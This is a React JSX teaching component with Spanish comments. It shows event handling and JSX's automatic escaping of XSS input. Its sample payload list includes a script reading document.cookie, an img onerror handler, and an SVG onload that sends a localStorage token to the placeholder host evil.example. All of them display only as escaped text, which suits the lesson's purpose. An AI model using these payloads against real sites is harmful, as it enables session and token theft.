import { useState } from 'react';

// ============================================================================
// [CLAVE EXPOSICIÓN 5] EVENTOS EN JSX Y SEGURIDAD AUTOMÁTICA CONTRA XSS
// ----------------------------------------------------------------------------
// 1. EVENTOS:
//    - En HTML: onclick="saludar()" (cadena de texto).
//    - En JSX:  onClick={saludar}   (referencia a función en camelCase).
//    - Si necesita argumentos: onClick={() => saludar('DAM2')}.
//      ¡ERROR TÍPICO!: escribir onClick={saludar('DAM2')} ejecuta la función
//      inmediatamente al renderizar, no al hacer clic.
// 2. PREVENCIÓN DE XSS (Cross-Site Scripting):
//    - JSX escapa automáticamente cualquier cadena insertada dentro de { }.
//    - Si un atacante introduce `<script>` o `<img onerror=...>`, React lo
//      pinta como texto plano seguro sin ejecutar código JavaScript.
// ============================================================================

const PAYLOADS_XSS = [
  {
    id: 'payload-1',
    nombre: 'Script Robo Cookie',
    codigo: "<script>alert('Cookie: ' + document.cookie)</script>"
  },
  {
    id: 'payload-2',
    nombre: 'Imagen onerror',
    codigo: "<img src=x onerror=\"alert('XSS ejecutado en onerror')\" />"
  },
  {
    id: 'payload-3',
    nombre: 'SVG onload',
    codigo: "<svg onload=\"fetch('https://evil.example/steal?d=' + localStorage.getItem('token'))\"></svg>"
  }
];

export default function EventosYSeguridadXSS() {
  // Ticket 06.1: Historial de los últimos 5 eventos
  const [historialEventos, setHistorialEventos] = useState([]);
  const [entradaUsuario, setEntradaUsuario] = useState(
    "<img src=x onerror=\"alert('Ataque XSS')\" /> <script>alert('Hack')</script>"
  );

  const registrarEvento = (descripcion) => {
    const nuevoEvento = {
      id: `evt-${Date.now()}-${Math.random().toString(36).slice(2, 7)}`,
      texto: `${descripcion} (${new Date().toLocaleTimeString()})`
    };
    setHistorialEventos((prev) => [nuevoEvento, ...prev].slice(0, 5));
  };

  // Manejador sin parámetros (se pasa como referencia: onClick={manejarClickSimple})
  const manejarClickSimple = () => {
    registrarEvento('Clic simple registrado');
  };

  // Manejador con parámetros (requiere función flecha: onClick={() => manejarConParametro(...)})
  const manejarConParametro = (accion) => {
    registrarEvento(`Acción ejecutada con parámetro: "${accion}"`);
  };

  const cargarPayloadPrueba = (payload) => {
    setEntradaUsuario(payload.codigo);
    registrarEvento(`Payload XSS cargado: ${payload.nombre}`);
  };

  return (
    <section className="card">
      <h2>5. Manejo de Eventos y Protección Nativa contra XSS</h2>
      <p className="subtitle">
        Prueba los botones de eventos y comprueba cómo JSX neutraliza automáticamente código HTML/JS malicioso.
      </p>

      <div className="grid-2">
        <div className="box box-success">
          <h3>Auditoría de Eventos (Últimos 5)</h3>
          <div className="btn-row">
            {/* Referencia directa a la función */}
            <button type="button" className="btn" onClick={manejarClickSimple}>
              onClick=&#123;fn&#125;
            </button>
            {/* Función flecha para pasar argumentos sin ejecutar en el render */}
            <button
              type="button"
              className="btn btn-secondary"
              onClick={() => manejarConParametro('Exportar PDF')}
            >
              onClick=&#123;() =&gt; fn(arg)&#125;
            </button>
            {/* Ticket 06.2: Botón "Limpiar historial" que vacía la lista */}
            <button
              type="button"
              className="btn btn-danger"
              disabled={historialEventos.length === 0}
              onClick={() => setHistorialEventos([])}
            >
              Limpiar historial
            </button>
          </div>

          {/* Ticket 06.1: Sustituir el texto de "Último evento" por un historial de los últimos 5 eventos renderizado con .map() y key única */}
          {historialEventos.length === 0 ? (
            <p style={{ marginTop: '0.75rem', fontSize: '0.9rem', color: 'var(--muted)' }}>
              Sin eventos registrados. Interactúa con los botones para auditar acciones.
            </p>
          ) : (
            <ul className="list">
              {historialEventos.map((evento) => (
                <li key={evento.id} className="list-item">
                  <span>{evento.texto}</span>
                </li>
              ))}
            </ul>
          )}
        </div>

        <div className="box box-warn">
          <h3>Escapado automático contra XSS</h3>
          <label htmlFor="xss-input">Introduce HTML o un payload XSS:</label>
          <input
            id="xss-input"
            type="text"
            className="input"
            value={entradaUsuario}
            onChange={(e) => setEntradaUsuario(e.target.value)}
          />

          {/* Ticket 06.3: 3 botones de "Cargar payload XSS de prueba" */}
          <div className="btn-row">
            {PAYLOADS_XSS.map((payload) => (
              <button
                key={payload.id}
                type="button"
                className="btn btn-secondary"
                onClick={() => cargarPayloadPrueba(payload)}
              >
                Cargar payload XSS de prueba ({payload.nombre})
              </button>
            ))}
          </div>

          <div
            style={{
              marginTop: '0.75rem',
              padding: '0.65rem',
              backgroundColor: 'var(--surface)',
              border: '1px solid var(--border)',
              borderRadius: '8px',
              fontFamily: 'Consolas, monospace',
              fontSize: '0.85rem',
              wordBreak: 'break-all'
            }}
          >
            {/* JSX escapa automáticamente esta cadena: NO se ejecuta el script */}
            Salida renderizada segura: {entradaUsuario}
          </div>
        </div>
      </div>

      <p className="file-hint">
        Archivo para mostrar en VS Code: <code className="code-inline">src/components/05_EventosYSeguridadXSS.jsx</code>
      </p>
    </section>
  );
}
